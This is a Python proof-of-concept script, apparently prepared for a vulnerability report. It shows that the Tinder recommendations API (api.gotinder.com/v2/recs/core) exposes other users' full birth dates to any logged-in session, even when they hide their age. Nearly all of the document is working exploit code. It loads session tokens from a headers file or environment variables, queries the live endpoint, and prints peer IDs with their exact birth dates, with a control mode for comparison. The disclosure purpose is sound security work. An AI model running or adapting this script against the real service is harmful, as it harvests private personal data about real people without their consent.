#!/usr/bin/env python3
"""Proof of concept: Excessive Data Exposure (CWE-359) on api.gotinder.com.

An ordinary logged-in Tinder customer session receives every recommended peer with the
full ISO-8601 birth_date timestamp (exact date of birth), although the web client only
renders a derived age number (and nothing at all when hide_age is set).

Usage:
    python3 finding-001            # attack run: session request, asserts full birth_date
    python3 finding-001 control    # control: same request WITHOUT a session -> 400 -> fails

Session headers are read from TINDER_HEADERS_FILE (default ~/.config/openhack/scan-headers),
or supplied via TINDER_AUTH_TOKEN plus TINDER_CLIENT_SESSION. If neither is set the script
reads the headers file a human triager exports from their browser as name: value lines.
"""
import json
import os
import re
import ssl
import sys
import urllib.error
import urllib.request

HOST = "https://api.gotinder.com"
PATH = "/v2/recs/core?locale=en"
ISO = re.compile(r"^\d{4}-\d{2}-\d{2}T\d{2}:\d{2}:\d{2}")

# Headers that carry the customer session; the marker header is added by the caller.
_SESSION_HEADERS = {"x-auth-token", "x-client-session", "tinder-version", "app-version",
                    "platform", "user-session-id", "app-session-id", "persistent-device-id",
                    "x-agent-signals", "x-client-trace", "app-session-time-elapsed",
                    "user-session-time-elapsed", "support-short-video", "accept-language",
                    "x-supported-image-formats", "origin", "referer", "x-openhack-engagement"}


def load_headers():
    """Return the request headers: env-supplied values win, else the ambient headers file."""
    headers = {"User-Agent": "openhack-poc/1.0", "Accept": "application/json"}
    token = os.environ.get("TINDER_AUTH_TOKEN", "").strip()
    client_session = os.environ.get("TINDER_CLIENT_SESSION", "").strip()
    if token:
        headers["X-Auth-Token"] = token
    if client_session:
        headers["X-Client-Session"] = client_session
    if token and client_session:
        headers.setdefault("Platform", "web")
        return headers
    path = os.environ.get("TINDER_HEADERS_FILE", os.path.expanduser("~/.config/openhack/scan-headers"))
    try:
        for line in open(path):
            line = line.strip()
            if not line or ":" not in line:
                continue
            name, value = line.split(":", 1)
            if name.strip().lower() in _SESSION_HEADERS:
                headers[name.strip()] = value.strip()
    except OSError:
        pass
    return headers


def _ssl_context():
    """Default verified TLS context; fall back to certifi / OS bundle when the local Python lacks roots."""
    for ca in (os.environ.get("SSL_CERT_FILE"), "/etc/ssl/cert.pem"):
        if ca and os.path.exists(ca):
            try:
                return ssl.create_default_context(cafile=ca)
            except Exception:
                pass
    try:
        import certifi
        return ssl.create_default_context(cafile=certifi.where())
    except Exception:
        return ssl.create_default_context()


def get(headers):
    request = urllib.request.Request(HOST + PATH, headers=headers, method="GET")
    try:
        with urllib.request.urlopen(request, timeout=30, context=_ssl_context()) as response:
            return response.status, response.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read().decode("utf-8", "replace")


def peer_birth_dates(body):
    """Return [(user_id, birth_date, hide_age)] for peers exposing a full ISO birth_date."""
    try:
        data = json.loads(body or "{}")
    except ValueError:
        return []
    results = (data.get("data") or {}).get("results") or []
    found = []
    for item in results:
        user = item.get("user") or {}
        birth = str(user.get("birth_date") or "")
        if ISO.match(birth):
            found.append((user.get("_id"), birth, user.get("hide_age")))
    return found


def main():
    control = len(sys.argv) > 1 and sys.argv[1].lower() == "control"
    if control:
        headers = {"User-Agent": "openhack-poc/1.0", "Accept": "application/json"}
    else:
        headers = load_headers()
    status, body = get(headers)
    exposed = peer_birth_dates(body)
    print("mode=%s status=%s body_bytes=%d peers_with_full_birth_date=%d"
          % ("control" if control else "attack", status, len(body), len(exposed)))
    for user_id, birth, hide_age in exposed[:5]:
        print("  peer %s birth_date=%s hide_age=%r" % (user_id, birth, hide_age))
    if control:
        # The unauthenticated request is refused (400 / no results): the same assertion fails.
        if status == 200 and exposed:
            print("control failed: unauthenticated call also exposed birth_date")
            sys.exit(0)
        print("control ok: no session -> no birth_date exposure (status %s)" % status)
        sys.exit(1)
    if status == 200 and exposed:
        print("POC-CONFIRMED: %d peers expose full birth_date over an ordinary customer session" % len(exposed))
        sys.exit(0)
    print("no full birth_date exposed (status %s)" % status)
    sys.exit(1)


if __name__ == "__main__":
    main()
